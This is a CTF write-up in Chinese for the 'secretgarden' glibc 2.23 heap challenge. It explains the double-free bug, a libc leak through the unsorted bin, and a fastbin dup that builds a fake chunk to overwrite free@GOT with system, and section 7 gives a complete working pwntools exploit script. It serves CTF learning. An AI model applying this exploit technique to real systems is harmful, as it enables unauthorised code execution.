# secretgarden（No PIE 版）— fastbin dup + 假块 + 改 GOT 拿 shell

> DASCTF CTF² 比赛题（菜单：add / visit / del / clean）
> 注：与 pwnable.tw 的 `pwnable_secret_garden` 同源；这里这道是 **PIE 关闭**的版本，打法走 GOT；PIE 版的假块要搬进 libc（`__malloc_hook-0x23`）
> 二进制：`secretgarden`，ELF64 x86-64，not stripped，13512 字节
> 保护：**No PIE / Partial RELRO / NX / 无 canary**
> 环境：libc **2.23**（Ubuntu 16.04）、`alarm(60)`、远程 9999 + SSL
> 利用链：**double free → fastbin dup → 假块落在 `.got.plt` 前 → `free@GOT = system` → `free("/bin/sh")`**
> 难度自评：7/10（堆技巧本身 6，坑在保护机制、输入方式和 libc 泄漏上）

---

## 0. 落地位置

离线库目录：`CTF_exp汇总_离线\19_secretgarden_堆题读题问答_2026-11-18\`

| 文件 | 说明 |
|---|---|
| `01_WP.md` | 本文件 |
| `00_问答整理.md` | 完整原理问答（结构体、fastbin、假块推导、GOT/RELRO、IDA 类型） |
| `exp_正确打法_泄libc写system.py` | 实测拿 flag 的 exp |
| `exp_magic路线_假设可用.py` | 走后门 `magic` 的失败路线（留作对照） |
| `secretgarden` | 题目二进制 |

---

## 1. 保护检查

```
RELRO:   Partial RELRO   → GOT 可写（把 free@GOT 改成 system）
Canary:  no canary
NX:      enabled
PIE:     No PIE (0x400000)  → 所有地址固定，可以硬编码假块地址
```

**No PIE + Partial RELRO** 是这题能打的前提：GOT 可写且地址固定。

> 坑：Partial RELRO 意味着**懒绑定**——程序里没调用过的函数，GOT 项还指着 PLT 桩（`0x4007xx`）。
> 所以「把某个 GOT 项改成程序内后门」不一定能跑，详见第 3 节。

---

## 2. 程序分析

### 2.1 结构体

```c
struct flower {          // malloc(0x28)，chunk 0x30
    int   in_used;       // +0x00（0x4~0x7 是 padding）
    char *name;          // +0x08  指向 malloc(size) 的缓冲区
    char  color[23];     // +0x10  scanf("%23s")，23 字节 + '\0' 正好填满结构体
};                       // 总大小 0x28
```

### 2.2 四个功能

```c
// 1 add
s = malloc(0x28); memset(s, 0, 0x28);
scanf("%u", &size);          // 注意：是 scanf，不是 read
buf = malloc(size);
read(0, buf, size);          // ← 唯一可控写入，长度由自己定
s->name = buf;
scanf("%23s", s->color);     // ← 需要空白符结束，必须带换行
s->in_used = 1;
flowerlist[第一个空槽] = s;

// 2 visit
if (flowerlist[i] && flowerlist[i]->in_used) {
    printf("Name ... %s", *(char **)(flowerlist[i] + 8));    // 解引用 name
    printf("Color ... %s", (char *)(flowerlist[i] + 0x10));  // 内嵌数组
}

// 3 del
scanf("%d", &idx);
if (idx <= 0x63 && flowerlist[idx]) {
    flowerlist[idx]->in_used = 0;     // 只清 in_used
    free(flowerlist[idx]->name);      // 只 free name，指针不置空
}                                     // flowerlist[idx] 也不清 ← 漏洞

// 4 clean
if (flowerlist[i] && !flowerlist[i]->in_used) {
    free(flowerlist[i]); flowerlist[i] = 0;
}
```

### 2.3 漏洞

`del` 做了两件事：清 `in_used`、`free(name)`；**但没清 `flowerlist[idx]`，也没清 `name` 指针**。
于是：

```
del(0) → free(name0)          // 指针还在
del(0) → 又 free(name0)       // double free
```

`visit` 被 `in_used` 挡住，没法直接 UAF 读；`color` 是内嵌数组，23 字节 + `\0` 刚好顶满结构体，
**没有溢出**。所以唯一洞就是 double free。

---

## 3. 后门 magic 是诱饵：为什么不能直接改成 magic

程序里有个 0 处调用过的函数 `magic @ 0x400c5e`（内容是 `system("/bin/sh")`），一眼看着像白送。
但这条路实测会崩，原因有两层：

1. **它得被「调用」才有用**：唯一办法是改某个 GOT 项 → 程序走到就跳 magic。
2. **假块入口决定了 payload 会踩坏动态链接器**：
   假块用户区从 `0x60200a` 开始写，payload 覆盖到：

   | 地址 | 内容 |
   |---|---|
   | `0x602008` | `GOT[1]` = `link_map` 指针 |
   | `0x602010` | `GOT[2]` = `_dl_runtime_resolve` |

   而 magic 内部调 `system`，`system` 此前**没被调用过**（懒绑定），第一次调用要走
   `PLT0 → _dl_runtime_resolve`，此时 `link_map` 已被写坏 → **直接 dumped core**。

实测远端：`timeout: the monitored command dumped core`，确认这条路死。

> **结论**：这题 magic 是诱饵。正确打法是**泄露 libc，把 `free@GOT` 写成真实的 `system` 地址**，
> 完全绕开懒绑定。

---

## 4. 泄露 libc：unsorted bin + 不同尺寸 split

free 掉 0x420 的块会进 unsorted bin，fd/bk 指向 `main_arena + 0x58`。

```python
add(1042, b'ndd')    # 0：chunk 0x420
add(1042, b'ndd1')   # 1：占住后面，防止 0 和 top 合并（合并了就没有 arena 指针）
dele(0)              # name0 -> unsorted bin
add(1000, b'A' * 8)  # 2：从 0x420 里切一块 0x400，只写 8 字节
# 切割后，chunk 的 bk（指向 arena）留在偏移 0x10+8 之后；read 只写了前 8 字节，
# 所以第 9 字节开始是残留的 arena 指针
```

`visit(2)` 拿回来的是 `'A'*8 + 6 字节 arena 指针`：

```python
raw  = ...                     # visit 里 Name 那一行
leak = u64(raw[-6:].ljust(8, b'\x00'))   # 只取低 6 字节（高 2 字节为 0）
libc = leak - 0x3c4b78                   # libc 2.23
system = libc + 0x45390
```

> **坑**：一开始用「同尺寸重新 malloc」想读残留指针，读回来只有 `A*8 + \0`——因为同样大小
> 的分配不会在中间留下 fd/bk。**必须用不同尺寸 split**（1042 → 1000），让块被切开，
> 尾部残留 arena 指针。

---

## 5. fastbin dup → 假块 → 写 GOT

### 5.1 目标

要一次 `malloc(0x50)`（chunk 0x60，fastbin index 4）返回 `0x60200a`（GOT 前），
这样 `read(0, buf, 0x50)` 就能从那里往后写，覆盖 `free@GOT`。

### 5.2 假块地址怎么来的

- 程序用 `read` 往 `buf` 写数据，`buf` 由 malloc 返回，**所以我们需要让 malloc 返回假块**；
- malloc 弹 fastbin 时会检查：`fastbin_index(chunksize(victim)) == idx`，
  即假块 `+0x08` 处的 size 字段必须落在 `[0x60, 0x70)`；
- ELF 里 `.got.plt[0] = &_DYNAMIC = 0x601e20`，内存字节 `20 1e 60 00`，
  所以 `0x602002` 处的值是 `0x60`；
- 于是取假块头 `0x601ffa`：`fake + 0x08 = 0x602002` 正好是 `0x60`，`fake + 0x10 = 0x60200a` 是用户区。

### 5.3 double free 时序（fastbin dup）

glibc 2.23 的 fastbin 有 `fasttop` 检查：`free(p)` 时如果 `p == fastbin[index]` 就报
`double free or corruption (fasttop)`。它比的是**链表头的 chunk 地址**，不读 fd。

所以 `free(A); free(B); free(A)` 就能绕过，形成环 `A → B → A`：

```python
add(0x50, b'A' * 8)   # 3
add(0x50, b'B' * 8)   # 4      ← 必须同尺寸，否则不在同一个 fastbin
dele(3); dele(4); dele(3)      # 环：A -> B -> A -> (B) ...
add(0x50, p64(FAKE))  # 5：弹 A，把 A->fd 改成假块地址
add(0x50, b'A')       # 6：弹 B
add(0x50, b'A')       # 7：弹 A，此时 head = FAKE
# 第 4 次 malloc：弹 FAKE，返回 0x60200a
```

填充公式：

```
用户区   = 假块地址 + 0x10
填充长度 = 目标地址 - 用户区 = 目标地址 - 假块地址 - 0x10
本例：0x602018 - 0x601ffa - 0x10 = 0x0e = 14
```

所以 payload 是 `b'A' * 14 + p64(system)`，只写 22 字节，不会碰到 `system@GOT(0x602028)`。

---

## 6. 触发

```python
add(8, b'/bin/sh\x00')   # 9：name 就是 "/bin/sh"
dele(9)                  # del 里 free(name) → 已变成 system → system("/bin/sh")
```

因为 `free@GOT` 已换成 `system`，`free(name)` 的参数天然是 `/bin/sh` 的地址，
**不需要另找「传参函数」**——这是这题最省事的一点。

> `dele(9)` 时不要 `recvuntil('Successful')`（要进 shell 了，没有这个输出），
> `wait=False` 直接跳过。

---

## 7. 完整 exp（实测拿 flag）

```python
from pwn import *

context(arch='amd64', os='linux', log_level='info')

HOST = "<实例地址>"          # 远程 9999，SSL
LEAK_OFF   = 0x3c4b78        # libc 2.23：unsorted bin 残留的 main_arena+0x58
SYSTEM_OFF = 0x45390         # libc 2.23：system
FAKE = 0x601ffa              # 假块头（size 字段在 0x602002 = 0x60）

p = remote(HOST, 9999, ssl=True, sni=HOST)


def add(size, name, color=b'A'):
    p.sendlineafter(b'Your choice :', b'1')
    p.sendlineafter(b'Length of the name :', str(size).encode())
    p.sendafter(b'The name of flower :', name)
    p.sendlineafter(b'The color of the flower :', color)
    p.recvuntil(b'Successful')


def dele(idx, wait=True):
    p.sendlineafter(b'Your choice :', b'3')
    p.sendlineafter(b'garden:', str(idx).encode())
    if wait:
        p.recvuntil(b'Successful')


# ① 泄露 libc：unsorted bin + 不同尺寸 split
add(1042, b'ndd')            # 0
add(1042, b'ndd1')           # 1
dele(0)
add(1000, b'A' * 8)          # 2
p.sendlineafter(b'Your choice :', b'2')
p.recvuntil(b'Name of the flower[2] :')
raw = p.recvuntil(b'\nColor of the flower[2] :')
raw = raw[:-len(b'\nColor of the flower[2] :')]
leak = u64(raw[-6:].ljust(8, b'\x00'))
libc = leak - LEAK_OFF
assert libc & 0xfff == 0
system = libc + SYSTEM_OFF

# ② fastbin dup → free@GOT = system
add(0x50, b'A' * 8)          # 3
add(0x50, b'B' * 8)          # 4
dele(3); dele(4); dele(3)
add(0x50, p64(FAKE))         # 5
add(0x50, b'A')              # 6
add(0x50, b'A')              # 7

p.sendlineafter(b'Your choice :', b'1')
p.sendlineafter(b'Length of the name :', b'80')
p.recvuntil(b'The name of flower :')
p.send(b'A' * 14 + p64(system))
p.recvuntil(b'The color of the flower :')
p.sendline(b'A')
p.recvuntil(b'Successful')

# ③ free("/bin/sh") → system("/bin/sh")
add(8, b'/bin/sh\x00')       # 9
dele(9, wait=False)

p.interactive()
```

> 远端 shell 里直接 `cat /flag`。

---

## 8. 踩坑对照

| # | 坑 | 原因 | 正确做法 |
|---|---|---|---|
| 1 | color 用 `send` 不带换行 | `scanf("%23s")` 要空白符才结束 | 用 `sendline` |
| 2 | 纯 `send` 不等提示，输入错位 | `main` 用 `read(0, buf, 8) + atoi`，会一次吞 8 字节 | 每条命令都 `sendlineafter` 对应提示 |
| 3 | 以为每次操作后都有 `Invalid choice` 回显 | `scanf` 把换行留在 stdio 缓冲，`read` 看不到 | 只等 `Successful`，别等别的 |
| 4 | double free 的两块尺寸不同（0x50 + 0x28） | 不同 fastbin，fasttop/环都构造不出来 | 两块必须同尺寸 |
| 5 | double free 后只 add 2 次 | 链上有 A、B、A 三个节点 | 需要 4 次：改 fd → 弹 B → 弹 A → 弹假块 |
| 6 | 直接打 magic | system 懒绑定 + 假块写坏 GOT[1]/GOT[2] → 崩 | 泄 libc，写真实 system |
| 7 | `0x16` 当十进制 16 | `0x16 = 22` | 填充 = 目标 − 假块 − 0x10 |
| 8 | 用同尺寸重新 malloc 读残留指针 | 同尺寸分配不留 fd/bk | 不同尺寸 split（1042 → 1000） |
| 9 | 6 秒卡顿导致 alarm(60) 超时 | `recvuntil` 等一个永远不来的串 | 只等已知固定输出 |

---

## 9. 关键地址

| 符号 | 地址 | 说明 |
|---|---|---|
| `free@GOT` | `0x602018` | 劫持目标（改成 system） |
| `puts@GOT` | `0x602020` | — |
| `system@GOT` | `0x602028` | — |
| `printf@GOT` | `0x602030` | — |
| `atoi@GOT` | `0x602078` | — |
| `flowerlist` | `0x6020c0` | 全局数组 |
| `flowercount` | `0x6020ac` | 计数 |
| `magic` | `0x400c5e` | 后门（诱饵） |
| 假块头 | `0x601ffa` | size 字段 = `0x602002` |
| 假块用户区 | `0x60200a` | malloc 返回值 |
| RELRO 只读区 | `0x601e08 – 0x602000` | 假块必须在只读区外 |

---

## 10. 这类题的识别特征 & 通用套路

满足下面几条就能套 `templates/fastbin_dup_fake_chunk.py`：

1. glibc **2.23/2.27，无 tcache**（有 tcache 就走 tcache poisoning，更简单）；
2. 有 **double free**（free 后不清指针 / 清数组项）；
3. **No PIE + Partial RELRO**（GOT 可写，地址固定）；
4. 需要泄露 libc：有 unsorted bin 操作（大块 free）。
5. 程序里有个"白送的后门"，但**懒绑定会踩雷** → 优先写真实 `system`。

核心三步不变：

```
泄 libc（unsorted bin） → fastbin dup 造假块写 GOT → 触发（free("/bin/sh") 或改 puts 参数）
```

找假块地址可以用离线脚本 `09_离线小工具\找假块地址_脚本.py`（会按 RELRO 范围过滤，
给 `--req` 和 `--target` 直接吐可用假块地址）。
